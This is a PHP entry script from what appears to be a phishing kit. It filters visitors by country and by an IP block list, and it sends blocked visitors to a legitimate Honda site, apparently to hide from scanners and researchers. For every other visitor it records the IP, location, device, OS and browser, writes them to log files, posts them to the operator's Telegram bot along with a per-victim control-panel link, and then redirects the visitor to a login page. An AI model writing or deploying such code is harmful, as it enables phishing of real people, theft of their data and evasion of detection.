<?php
	error_reporting(0);
    session_start();
	include "./libraries/geoplugin.class.php";
	include "./libraries/UserInfo.php";
    include "./antibots-debug/antibots.php";
	include "./setting/config.php";
	include "./setting/functions.php";

    function isBlocked($ip) {
        $blockedIPs = file_get_contents('./panel/actions/blocked_ips.txt');
        return strpos($blockedIPs, $ip) !== false;
    }
    
    $userIP = get_client_ip();

    if ($userIP !== '127.0.0.1' && isBlocked($userIP)) {
        header("Location: https://www.superhonda.com/");
        exit();
    }

	$ip = get_client_ip();
	// Utiliser uniquement IP-API.com (fiable)
	$geo_url = "http://ip-api.com/json/{$ip}?fields=status,country,countryCode,city";
	$context = stream_context_create([
	    'http' => [
	        'timeout' => 5,
	        'user_agent' => 'Mozilla/5.0 (compatible; GeoCheck/1.0)'
	    ]
	]);
	$geo_response = @file_get_contents($geo_url, false, $context);
	
	$geoplugin = new stdClass();
	$geoplugin->countryName = null;
	$geoplugin->countryCode = null;
	$geoplugin->city = null;
	
	if ($geo_response !== false) {
	    $geo_data = json_decode($geo_response, true);
	    if (isset($geo_data['status']) && $geo_data['status'] === 'success') {
	        $geoplugin->countryName = $geo_data['country'];
	        $geoplugin->countryCode = $geo_data['countryCode'];
	        $geoplugin->city = $geo_data['city'];
	    }
	}
 	
	// Country allowlist: FI (Finland), MA (Morocco) only
	$allowedCountries = ['FI','MA'];
	
	// Debug: Log pour diagnostiquer les problèmes
	if ($ip !== '127.0.0.1') {
	    error_log("DEBUG IP: {$ip} | Country: " . ($geoplugin->countryCode ?? 'NULL') . " | Allowed: " . (in_array($geoplugin->countryCode, $allowedCountries, true) ? 'YES' : 'NO'));
	}
	
    if ($ip !== '127.0.0.1' && (empty($geoplugin->countryCode) || !in_array($geoplugin->countryCode, $allowedCountries, true))) {
                
        header("Location: https://www.superhonda.com/");
        exit();
    }
	$present_time = date("H:i:s"."-"."m/d/y");
 
	if ($_SERVER['HTTP_HOST'] === "localhost") {
        $_SERVER['HTTP_HOST'] = "127.0.0.1";
    }
    
    // Détecter automatiquement le protocole (HTTP ou HTTPS)
    $protocol = (!empty($_SERVER['HTTPS']) && $_SERVER['HTTPS'] !== 'off') || $_SERVER['SERVER_PORT'] == 443 ? "https://" : "http://";

    $statics_file = "./panel/get-panel/statics.json";
    $statics_data = file_get_contents($statics_file);
    $panel_data = json_decode($statics_data, true);
    $panel_data['total_visit'] += 1;
    $updated_statics_data = json_encode($panel_data);
    file_put_contents($statics_file, $updated_statics_data);

    $currentUrl = $protocol . $_SERVER['HTTP_HOST'] . $_SERVER['REQUEST_URI'];
    $parsedUrl = parse_url($currentUrl);
    $path = isset($parsedUrl['path']) ? $parsedUrl['path'] : '';
    $segments = explode('/', trim($path, '/'));
    $firstFolder = !empty($segments[0]) ? $segments[0] : 'default_folder';
    $newLink = $protocol . $_SERVER['HTTP_HOST'] . dirname($_SERVER['REQUEST_URI']) . "/control-panel/panel.php?id_user=$ip";

    $randomNumber = rand(0, 1000000);
    $user_ip = get_client_ip(). " - " . $geoplugin->countryCode; 
    $id_user = $randomNumber; 
    $current_page = "IN WEBSITE"; 
    $timestamp =  date("Y-m-d H:i:s");
    $userStatus = "<span class='online'>Online</span>";
    $user_agent =   "DEVICE: ".UserInfo::get_device() ."</br>"."SYSTEM: ". UserInfo::get_os() ."</br>"."BROWSER: ".UserInfo::get_browser();
    $link_panel = $newLink;
    $remove_ID = str_replace(".", "-", $ip).".json";
    $block_user = get_client_ip();
    $user_data = "$id_user,$user_ip,$timestamp,$user_agent,$link_panel,$remove_ID,$block_user\n";
    file_put_contents("./panel/get-panel/info-panel.txt", $user_data, FILE_APPEND);

    $_SESSION["panel_control"] = $link_panel;
    $_SESSION["id_user"] = $id_user;

    $user_data = array(
        'userStatus' => $userStatus,
        'id_user' => $id_user,
        'current_page' => $current_page,
        'user_ip' => $user_ip,
        'timestamp' => $timestamp,
        'user_agent' => $user_agent,
        'token' => "",
        "data" => array(
            'data_1' => "",
            'data_2' => "",
            'data_3' => "",
            'data_4' => "",
        ),
        'redirect_user' => " " 
    );

    $json_data = json_encode($user_data);
    $name_file = str_replace(".", "-", $ip);
    $file_path = "./panel/storage/{$name_file}.json";

    if (file_exists($file_path)) {
        unlink($file_path);
    }
    
    file_put_contents($file_path, $json_data);

    // Send Data To Telegram :
    $country_info = !empty($geoplugin->countryName) ? $geoplugin->countryName . " (" . $geoplugin->countryCode . ")" : "Unknown";
    $city_info = !empty($geoplugin->city) ? $geoplugin->city : "Unknown";
    
    $message =
    "💻[:: NEW VISIT LOG ::]💻\r\n" . 
    "🌍 IP: " . get_client_ip() . "\r\n" . 
    "🚩 COUNTRY: " . $country_info . "\r\n" . 
    "📍 CITY: " . $city_info . "\r\n" . 
    "🖥️ DEVICE: " . UserInfo::get_device() . "\r\n" .
    "💿 OS: " . UserInfo::get_os() . "\r\n" .
    "🌐 BROWSER: " . UserInfo::get_browser() . "\r\n" .
    "🕒 TIME: " . $present_time . "\r\n";

    $bot_url  = TOKEN;
    $chat_id  = CHATID;
    $host = $link_panel;
    
    $keyboard = json_encode([
        "inline_keyboard" => [

                [
                    [
                        "text" => '🕹 PaneL Control For : [ ' . get_client_ip() . " - " . $geoplugin->countryCode.' ]',
                        "url" => "$host"
                    ]
    
                ],
        ]
    ]);

    // Send Telegram notification
    $parameters = [
        "chat_id" => $chat_id,
        "text" => $message,
        "reply_markup" => $keyboard,
    ];
    $website_telegram = "https://api.telegram.org/bot{$bot_url}";
    $ch = curl_init($website_telegram . '/sendMessage');
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
    curl_setopt($ch, CURLOPT_POST, 1);
    curl_setopt($ch, CURLOPT_POSTFIELDS, ($parameters));
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    curl_exec($ch);
    curl_close($ch);

    // Save Data In Document Text :
    $text_to_result = "========= VISIT =========\r\n" . 
    "IP - ".get_client_ip()."\t\t | \t\t". 
    $geoplugin->countryCode ."\r\n". 
    " DEVICE = " .UserInfo::get_device()."\r\n".
    " SYSTEM TYPE = ". UserInfo::get_os()."\r\n". 
    " BROWSER VISIT = ". UserInfo::get_browser()."\r\n".
    "DATE AND TIME = ". $present_time ."\r\n";

    $file = @fopen("/tmp/file.txt", "a");
if ($file) {
    fwrite($file, $text_to_result . "\n");
    fclose($file);
}

    
    echo 
    "<script>
        window.location = './pages/login.php';
    </script>";
exit;
?>
